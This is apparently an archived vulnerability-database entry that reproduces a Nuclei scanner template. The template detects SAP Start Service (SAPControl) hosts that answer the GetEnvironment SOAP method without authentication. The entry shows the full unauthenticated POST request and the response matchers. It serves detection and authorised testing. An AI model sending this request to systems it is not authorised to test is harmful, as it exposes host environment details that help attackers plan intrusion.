---
title: 'sap-getenvironment-disclosure: SAPControl GetEnvironment - Disclosure'
cve: ''
severity: 中危
type: ''
vendor: ''
product: SAPControl GetEnvironment
published: '2026-02-24'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/sap/sap-getenvironment-disclosure.yaml
biupoc_url: https://poc.biu.life/ti/y11sF8u-_pp9xGoUABI30kHLgiA5Pbkf2bgQwGxj2ILK15MndbGFxbIjgE3u4AcI59S6zkoMSe2SkcMh7Pc1wfL93e9rhNduZt_u_UBy
references:
- https://pentest-tools.com/vulnerabilities-exploits/sapcontrol-getenvironment-disclosure_28810
- https://github.com/l4rm4nd/SAP-Nuclei-Templates
- https://cve.imfht.com/poc_detail/2f4a71dab9e172c6a2ffb6c80a5d294f011f4148
- https://github.com/projectdiscovery/nuclei-templates
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v10.3.9
---

# sap-getenvironment-disclosure: SAPControl GetEnvironment - Disclosure

> 数据来源：[BiuPoC](https://poc.biu.life/ti/y11sF8u-_pp9xGoUABI30kHLgiA5Pbkf2bgQwGxj2ILK15MndbGFxbIjgE3u4AcI59S6zkoMSe2SkcMh7Pc1wfL93e9rhNduZt_u_UBy) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **影响产品**：SAPControl GetEnvironment
- **收录日期**：2026-02-24
- **PoC 状态**：Public

## 描述

Detected SAP systems where the SAP Start Service (sapstartsrv) SAPControl SOAP web service exposes the GetEnvironment web method without authentication.

## PoC

```yaml
id: sap-getenvironment-disclosure

info:
  name: SAPControl GetEnvironment - Disclosure
  author: LRVT,l4rm4nd
  severity: medium
  description: |
    Detected SAP systems where the SAP Start Service (sapstartsrv) SAPControl SOAP web service exposes the GetEnvironment web method without authentication.
  reference:
    - https://help.sap.com/docs/SUPPORT_CONTENT/si/3362959700.html
    - https://itsiti.com/csmon/
    - https://docs.avantra.com/api/latest/js/sap-control.html
  metadata:
    max-request: 1
  tags: misconfig,sap,soap,env,exposure

http:
  - raw:
      - |
        POST / HTTP/1.1
        Host: {{Hostname}}
        Content-Type: text/xml; charset=UTF-8
        SOAPAction: '""'

        <?xml version="1.0" encoding="utf-8"?>
        <SOAP-ENV:Envelope xmlns:SOAP-ENV="http://schemas.xmlsoap.org/soap/envelope/">
          <SOAP-ENV:Header>
            <sapsess:Session xmlns:sapsess="http://www.sap.com/webas/630/soap/features/session/">
              <enableSession>true</enableSession>
            </sapsess:Session>
          </SOAP-ENV:Header>
          <SOAP-ENV:Body>
            <ns1:GetEnvironment xmlns:ns1="urn:SAPControl"/>
          </SOAP-ENV:Body>
        </SOAP-ENV:Envelope>

    matchers-condition: and
    matchers:
      - type: word
        part: body
        words:
          - "GetEnvironmentResponse"

      - type: word
        part: body
        words:
          - "LOGNAME="
          - "USER="
        condition: and

      - type: status
        status:
          - 200
# digest: 490a0046304402204f35a2e8a02dfd581946eda7657354d33dcceb3c9dec113f8ee4025feac4254702202fa42b4eb550a189fe7c19bc577c6e947ddff516726ef572cc16b2d729b7b8cd:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2026/2026_sap-getenvironment-disclosure-sapcontrol-getenvironment-disclosure.yaml`](../../pocs/2026/2026_sap-getenvironment-disclosure-sapcontrol-getenvironment-disclosure.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/sap/sap-getenvironment-disclosure.yaml
- https://pentest-tools.com/vulnerabilities-exploits/sapcontrol-getenvironment-disclosure_28810
- https://github.com/l4rm4nd/SAP-Nuclei-Templates
- https://cve.imfht.com/poc_detail/2f4a71dab9e172c6a2ffb6c80a5d294f011f4148
- https://github.com/projectdiscovery/nuclei-templates
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v10.3.9
